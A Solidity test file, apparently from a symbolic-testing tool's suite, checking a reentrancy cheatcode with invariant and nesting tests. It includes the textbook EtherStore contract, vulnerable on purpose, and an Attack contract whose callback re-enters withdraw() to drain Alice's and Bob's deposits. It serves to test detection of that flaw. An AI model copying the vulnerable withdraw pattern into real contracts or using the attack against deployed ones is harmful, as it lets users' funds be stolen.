// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Cheats} from "./Cheats.sol";

/*
EtherStore is a contract where you can deposit and withdraw ETH.
This contract is vulnerable to re-entrancy attack.
Let's see why.

1. Deploy EtherStore
2. Deposit 1 Ether each from Account 1 (Alice) and Account 2 (Bob) into EtherStore
3. Deploy Attack with address of EtherStore
4. Call Attack.attack sending 1 ether (using Account 3 (Eve)).
   You will get 3 Ethers back (2 Ether stolen from Alice and Bob,
   plus 1 Ether sent from this contract).

What happened?
Attack was able to call EtherStore.withdraw multiple times before
EtherStore.withdraw finished executing.

Here is how the functions were called
- Attack.attack
- EtherStore.deposit
- EtherStore.withdraw
- Attack receive (receives 1 Ether)
- EtherStore.withdraw
- Attack receive (receives 1 Ether)
- EtherStore.withdraw
- Attack receive (receives 1 Ether)
*/

/*
This contract example is from Alex the co-founder of recon/chimera framework. He's knowledgeable in fuzzing with echidna and medusa. Here's his ideal design for a contract echidna or medusa can use to fuzz reentrancy.
### Reentrancy Ideal
```js
contract ReentrancyHandlerIdeal {
/// TargetFunctions for each option
function option1() public {}

function option2() public{}

// Reentrancy Handler
// Tells the fuzzer to treat this contract as the target contract

fallback() external payable {
vm.fuzzFromHere();
    }
}

```
*/

contract EtherStore {
    mapping(address => uint256) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint256 bal = balances[msg.sender];
        require(bal > 0);

        (bool sent,) = msg.sender.call{value: bal}("");
        require(sent, "Failed to send Ether");

        balances[msg.sender] = 0;
    }

    // Helper function to check the balance of this contract
    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}

contract Attack {
    EtherStore public etherStore;
    uint256 public constant AMOUNT = 1 ether;

    constructor(address _etherStoreAddress) {
        etherStore = EtherStore(_etherStoreAddress);
    }

    // Receive is called when EtherStore sends Ether to this contract: the call has no
    // calldata.
    receive() external payable {
        if (address(etherStore).balance >= AMOUNT) {
            etherStore.withdraw();
        }
    }

    function attack() external payable {
        require(msg.value >= AMOUNT);
        etherStore.deposit{value: AMOUNT}();
        etherStore.withdraw();
    }

    // Helper function to check the balance of this contract
    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}

/// Funds Attack's exploit from its own balance, so attack() takes no ether from its caller.
contract AttackHandler {
    Attack internal immutable attacker;

    constructor(Attack attacker_) {
        attacker = attacker_;
    }

    function attack() external {
        attacker.attack{value: 1 ether}();
    }
}

/// An EtherStore holding a deposit of 1 ether each from Alice and Bob.
abstract contract EtherStoreDeposits is Cheats {
    address internal constant ALICE = address(0xA11CE);
    address internal constant BOB = address(0xB0B);
    EtherStore internal store;

    function deposits() internal {
        store = new EtherStore();
        vm.deal(ALICE, 1 ether);
        vm.prank(ALICE);
        store.deposit{value: 1 ether}();
        vm.deal(BOB, 1 ether);
        vm.prank(BOB);
        store.deposit{value: 1 ether}();
    }

    /// The store holds at least what it owes Alice and Bob.
    function solvent() internal view returns (bool) {
        return address(store).balance >= store.balances(ALICE) + store.balances(BOB);
    }
}

/// The hand-written exploit. invariant_solvent FAILs after AttackHandler.attack(): Attack's
/// receive re-enters withdraw() until the store is empty.
contract ReentrancyAttackTest is EtherStoreDeposits {
    AttackHandler internal handler;

    function setUp() public {
        deposits();
        handler = new AttackHandler(new Attack(address(store)));
        vm.deal(address(handler), 1 ether);
    }

    function targetContracts() public view returns (address[] memory list) {
        list = new address[](1);
        list[0] = address(handler);
    }

    function invariant_solvent() public view {
        assert(solvent());
    }
}

/// A handler with no exploit written: when the store calls back, svm.executeFromHere()
/// runs one of the handler's own functions from inside the callback.
contract ReentrantHandler is Cheats {
    EtherStore internal immutable store;

    constructor(EtherStore store_) {
        store = store_;
    }

    function deposit(uint256 amount) external {
        store.deposit{value: amount}();
    }

    function withdraw() external {
        store.withdraw();
    }

    receive() external payable {
        svm.executeFromHere();
    }
}

/// invariant_solvent FAILs after deposit(amount), then withdraw(), whose callback runs
/// withdraw() again before the balance is cleared.
contract ReentrancyExecuteFromHereTest is EtherStoreDeposits {
    ReentrantHandler internal handler;

    function setUp() public {
        deposits();
        handler = new ReentrantHandler(store);
        vm.deal(address(handler), 1 ether);
    }

    function targetContracts() public view returns (address[] memory list) {
        list = new address[](1);
        list[0] = address(handler);
    }

    function invariant_solvent() public view {
        assert(solvent());
    }
}

/// Counts how deep its callbacks nest: poke() calls back its caller, which may poke again.
contract Nest {
    uint256 public depth;
    uint256 public deepest;

    function poke() external {
        depth += 1;
        if (depth > deepest) {
            deepest = depth;
        }
        (bool ok,) = msg.sender.call("");
        ok;
        depth -= 1;
    }
}

/// Pokes Nest, and from Nest's callback runs its own functions: poke() again, boom(),
/// which changes its state and reverts, or mark(), which needs pokes nested two deep.
contract NestHandler is Cheats {
    Nest public immutable nest;
    bool public dirty;
    bool public marked;

    constructor(Nest nest_) {
        nest = nest_;
    }

    function poke() external {
        nest.poke();
    }

    function boom() external {
        dirty = true;
        revert();
    }

    function mark() external {
        require(nest.deepest() >= 2);
        marked = true;
    }

    receive() external payable {
        svm.executeFromHere();
    }
}

/// BOUNDED by --reentry-depth: the callback's poke() is one reentry deep, and its own
/// callback only returns, so pokes nest two deep. invariant_shallow FAILs with
/// --reentry-depth 2, where they nest three deep. invariant_clean holds within the bound:
/// boom()'s change is undone with its revert, and executeFromHere returns all the same.
contract ReentrancyDepthTest {
    NestHandler internal handler;

    function setUp() public {
        handler = new NestHandler(new Nest());
    }

    function targetContracts() public view returns (address[] memory list) {
        list = new address[](1);
        list[0] = address(handler);
    }

    /// @custom:halmos --invariant-depth 1
    function invariant_shallow() public view {
        assert(handler.nest().deepest() < 3);
    }

    /// @custom:halmos --invariant-depth 1
    function invariant_clean() public view {
        assert(!handler.dirty());
    }

    /// FAILs after poke(), whose callback pokes again, then mark(): the counterexample
    /// shows the reentry inside the first call.
    function invariant_unmarked() public view {
        assert(!handler.marked());
    }
}

/// As Chimera lays it out, the test contract is its own handler: executeFromHere never
/// runs setUp() or an invariant again, only ping(). BOUNDED: ping()'s callback pings once
/// more, whose own callback only returns.
contract ReentrancySelfHandlerTest is Cheats {
    Nest internal nest;
    uint256 internal setUps;

    function setUp() public {
        setUps += 1;
        nest = new Nest();
    }

    function targetContracts() public view returns (address[] memory list) {
        list = new address[](1);
        list[0] = address(this);
    }

    function ping() external {
        nest.poke();
    }

    /// @custom:halmos --invariant-depth 1
    function invariant_set_up_once() public view {
        assert(setUps == 1);
    }

    receive() external payable {
        svm.executeFromHere();
    }
}

/// executeFromHere in a check_ test. check_withdraw_is_safe FAILs: withdraw()'s callback
/// runs withdraw() again, and the counterexample says so.
contract ReentrancyCheckTest is EtherStoreDeposits {
    ReentrantHandler internal handler;

    function setUp() public {
        deposits();
        handler = new ReentrantHandler(store);
        vm.deal(address(handler), 1 ether);
    }

    function check_withdraw_is_safe() public {
        handler.deposit(1 ether);
        handler.withdraw();
        assert(solvent());
    }
}

/// Pokes Nest, and flags a callback one poke deep in which executeFromHere changed
/// nothing: it returned at once, or ran a call that was undone.
contract FlagHandler is Cheats {
    Nest public immutable nest;
    uint256 public pokes;
    bool public flagged;

    constructor(Nest nest_) {
        nest = nest_;
    }

    function poke() external {
        pokes += 1;
        nest.poke();
    }

    receive() external payable {
        uint256 before = pokes;
        svm.executeFromHere();
        if (pokes == before && nest.depth() == 1) {
            flagged = true;
        }
    }
}

/// As FlagHandler, with boom(), whose poke is undone with its revert.
contract BoomFlagHandler is FlagHandler {
    constructor(Nest nest_) FlagHandler(nest_) {}

    function boom() external {
        pokes += 1;
        revert();
    }
}

/// invariant_unflagged FAILs after poke(), whose callback's executeFromHere returns at
/// once, and the code after it runs.
contract ReentrancyReturnedTest {
    FlagHandler internal handler;

    function setUp() public {
        handler = new FlagHandler(new Nest());
    }

    function targetContracts() public view returns (address[] memory list) {
        list = new address[](1);
        list[0] = address(handler);
    }

    /// @custom:halmos --invariant-depth 1
    function invariant_unflagged() public view {
        assert(!handler.flagged());
    }

    /// BOUNDED: poke()'s callback pokes again, whose own callback only returns.
    function check_poke_counts() public {
        handler.poke();
        assert(handler.pokes() >= 1);
    }
}

/// invariant_unflagged FAILs after poke(), whose callback runs boom(): the revert undoes
/// boom()'s poke, and executeFromHere returns all the same.
contract ReentrancyRevertedTest {
    BoomFlagHandler internal handler;

    function setUp() public {
        handler = new BoomFlagHandler(new Nest());
    }

    function targetContracts() public view returns (address[] memory list) {
        list = new address[](1);
        list[0] = address(handler);
    }

    /// @custom:halmos --invariant-depth 1
    function invariant_unflagged() public view {
        assert(!handler.flagged());
    }
}

/// Calls its caller back twice.
contract Twice {
    function poke() external {
        (bool ok,) = msg.sender.call("");
        (ok,) = msg.sender.call("");
        ok;
    }
}

/// Pokes Twice, and from either callback runs hit() or poke() again.
contract TwiceHandler is Cheats {
    Twice internal immutable twice;
    uint256 public hits;

    constructor(Twice twice_) {
        twice = twice_;
    }

    function poke() external {
        twice.poke();
    }

    function hit() external {
        hits += 1;
    }

    receive() external payable {
        svm.executeFromHere();
    }
}

/// invariant_one_hit FAILs after poke(), whose two callbacks each run hit(): reentries
/// one after another in a transaction each count from the same depth.
contract ReentrancyTwiceTest {
    TwiceHandler internal handler;

    function setUp() public {
        handler = new TwiceHandler(new Twice());
    }

    function targetContracts() public view returns (address[] memory list) {
        list = new address[](1);
        list[0] = address(handler);
    }

    /// @custom:halmos --invariant-depth 1
    function invariant_one_hit() public view {
        assert(handler.hits() < 2);
    }
}
